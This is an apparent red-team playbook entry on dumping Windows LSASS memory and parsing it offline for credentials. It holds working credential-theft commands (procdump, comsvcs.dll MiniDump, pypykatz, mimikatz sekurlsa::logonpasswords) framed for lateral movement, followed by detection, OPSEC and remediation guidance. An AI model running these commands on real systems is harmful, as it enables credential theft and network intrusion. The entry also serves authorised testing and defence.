---
id: CA-LSASS-DUMP
title: "LSASS Memory Dump & Offline Credential Parsing"
category: credential-access
attack: ["T1003.001"]
platforms: ["windows"]
tags: ["mimikatz", "lsass", "dpapi", "comsvcs", "pypykatz"]
tools: ["procdump", "mimikatz", "pypykatz", "nanodump", "comsvcs.dll"]
risk: high
---
# LSASS Memory Dump & Offline Credential Parsing

> **ATT&CK:** T1003.001 · **Category:** Credential Access · **Platforms:** windows · **OPSEC risk:** high

## Overview

LSASS (Local Security Authority Subsystem Service) caches credential material for interactive and service logons: NTLM hashes, Kerberos tickets/keys, and, where WDigest is enabled, cleartext passwords. On an engagement, after gaining local admin/SYSTEM you dump LSASS memory and parse it offline to harvest hashes and tickets for lateral movement (pass-the-hash, overpass-the-hash). Dumping on disk and parsing off-host (pypykatz) avoids running flagged binaries like mimikatz on the target.

## Commands

```bash
# Find the LSASS PID (needed for the comsvcs LOLBin method).
tasklist /fi "imagename eq lsass.exe"
# Sysinternals ProcDump full memory dump of LSASS (signed binary).
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
# Living-off-the-land dump via the built-in comsvcs.dll MiniDump export; no external tool on disk.
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Windows\Temp\lsass.dmp full
# Parse the dump OFFLINE on the attacker host (no mimikatz on target).
pypykatz lsa minidump C:\Windows\Temp\lsass.dmp
# Extract creds directly from live LSASS (noisy, heavily signatured).
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
# Parse a previously captured dump with mimikatz offline.
mimikatz.exe "privilege::debug" "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" "exit"
```

## Detection & OPSEC

Very high-signal on modern EDR. Any handle opened to lsass.exe with memory-read rights is logged by Sysmon Event ID 10 (ProcessAccess) where GrantedAccess masks such as 0x1010, 0x1410, 0x143a or 0x1fffff flag credential theft; MDE/Defender raise dedicated 'LSASS access/credential theft' alerts. The comsvcs method is detectable by rundll32.exe spawning with a MiniDump command line and lsass as the source (Sysmon EID 1). Writing a *.dmp file triggers file-creation telemetry (Sysmon EID 11) and FIM. mimikatz strings/behaviour are signatured by AV and memory scanners. Security 4656/4663 object-access events fire if a SACL is set on the LSASS process.

## Remediation

Enable LSA Protection (RunAsPPL) and, where supported, Credential Guard (VBS-isolated LSA) so LSASS secrets are not readable from user space. Set WDigest UseLogonCredentials=0 (default on modern Windows) so cleartext is not cached. Enable the Attack Surface Reduction rule 'Block credential stealing from the Windows LSASS subsystem' (GUID 9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2). Restrict and monitor SeDebugPrivilege, enforce tiered admin so high-value creds never land on workstations, and alert on Sysmon EID 10 handles to lsass with suspicious GrantedAccess and on *.dmp creation in temp paths.

## References

- https://attack.mitre.org/techniques/T1003/001/
- https://github.com/skelsec/pypykatz
- https://book.hacktricks.xyz/windows-hardening/stealing-credentials

